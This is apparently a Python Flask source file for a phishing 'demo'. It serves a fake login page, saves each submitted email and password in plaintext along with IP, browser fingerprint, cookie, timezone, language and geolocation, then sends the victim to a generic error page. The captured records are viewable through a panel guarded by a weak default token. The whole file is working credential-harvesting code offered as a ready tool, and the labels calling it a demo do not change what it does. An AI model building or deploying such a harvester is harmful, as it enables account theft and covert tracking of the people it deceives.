\
from flask import Flask, render_template, request, redirect, url_for, make_response, abort
import sqlite3, datetime, os
from user_agents import parse as ua_parse

DB_PATH = os.path.join(os.path.dirname(__file__), "demo.db")
ADMIN_TOKEN = os.environ.get("ADMIN_TOKEN", "admin123")  # cambia este valor o usa variable de entorno
app = Flask(__name__)

def init_db():
    with sqlite3.connect(DB_PATH) as conn:
        c = conn.cursor()
        c.execute("""
            CREATE TABLE IF NOT EXISTS submissions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                email TEXT,
                password TEXT,
                user_agent TEXT,
                browser_name TEXT,
                browser_version TEXT,
                os_family TEXT,
                device_family TEXT,
                ip TEXT,
                cookie_val TEXT,
                screen_resolution TEXT,
                timezone TEXT,
                language TEXT,
                geo_lat REAL,
                geo_lon REAL,
                created_at TEXT
            );
        """)
        conn.commit()

init_db()

def insert_submission(payload: dict):
    with sqlite3.connect(DB_PATH) as conn:
        c = conn.cursor()
        c.execute("""
            INSERT INTO submissions(
                email, password, user_agent, browser_name, browser_version,
                os_family, device_family, ip, cookie_val, screen_resolution,
                timezone, language, geo_lat, geo_lon, created_at
            ) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?);
        """, (
            payload.get("email"),
            payload.get("password"),
            payload.get("user_agent"),
            payload.get("browser_name"),
            payload.get("browser_version"),
            payload.get("os_family"),
            payload.get("device_family"),
            payload.get("ip"),
            payload.get("cookie_val"),
            payload.get("screen_resolution"),
            payload.get("timezone"),
            payload.get("language"),
            payload.get("geo_lat"),
            payload.get("geo_lon"),
            datetime.datetime.utcnow().isoformat(),
        ))
        conn.commit()

def fetch_all():
    with sqlite3.connect(DB_PATH) as conn:
        c = conn.cursor()
        rows = c.execute("SELECT id, email, user_agent, browser_name, browser_version, os_family, device_family, ip, cookie_val, screen_resolution, timezone, language, geo_lat, geo_lon, created_at FROM submissions ORDER BY id DESC;").fetchall()
        return rows

@app.route("/", methods=["GET"])
def home():
    resp = make_response(render_template("login.html"))
    if not request.cookies.get("cookie_demo"):
        resp.set_cookie("cookie_demo", "demo-"+datetime.datetime.utcnow().strftime("%Y%m%d%H%M%S"), httponly=True, samesite="Lax")
    return resp

@app.route("/submit", methods=["POST"])
def submit():
    # Server-side fields
    email = request.form.get("email") or "(demo)"
    password = request.form.get("password") or "(demo)"
    ua_raw = request.headers.get("User-Agent", "")
    ip = request.remote_addr or ""
    cookie_val = request.cookies.get("cookie_demo", "")

    # Parse UA safely
    ua = ua_parse(ua_raw)
    browser_name = ua.browser.family or ""
    browser_version = ".".join([p for p in [ua.browser.version_string] if p])
    os_family = ua.os.family or ""
    device_family = ua.device.family or ""

    # Client metadata
    screen_resolution = request.form.get("screen_resolution", "")
    timezone = request.form.get("timezone", "")
    language = request.form.get("language", "")
    geo_lat = request.form.get("geo_lat")
    geo_lon = request.form.get("geo_lon")
    try:
        geo_lat = float(geo_lat) if geo_lat else None
        geo_lon = float(geo_lon) if geo_lon else None
    except ValueError:
        geo_lat = geo_lon = None

    payload = dict(
        email=email, password=password, user_agent=ua_raw, browser_name=browser_name,
        browser_version=browser_version, os_family=os_family, device_family=device_family,
        ip=ip, cookie_val=cookie_val, screen_resolution=screen_resolution,
        timezone=timezone, language=language, geo_lat=geo_lat, geo_lon=geo_lon
    )
    insert_submission(payload)
    # Always send user to a generic error page
    return redirect(url_for("error_msg"))

@app.route("/panel", methods=["GET"])
def panel():
    # Visible only with token ?key=<ADMIN_TOKEN>
    key = request.args.get("key")
    if key != ADMIN_TOKEN:
        return abort(403)
    rows = fetch_all()
    return render_template("panel.html", rows=rows)

@app.route("/error", methods=["GET"])
def error_msg():
    return render_template("error.html")

if __name__ == "__main__":
    app.run(debug=True)
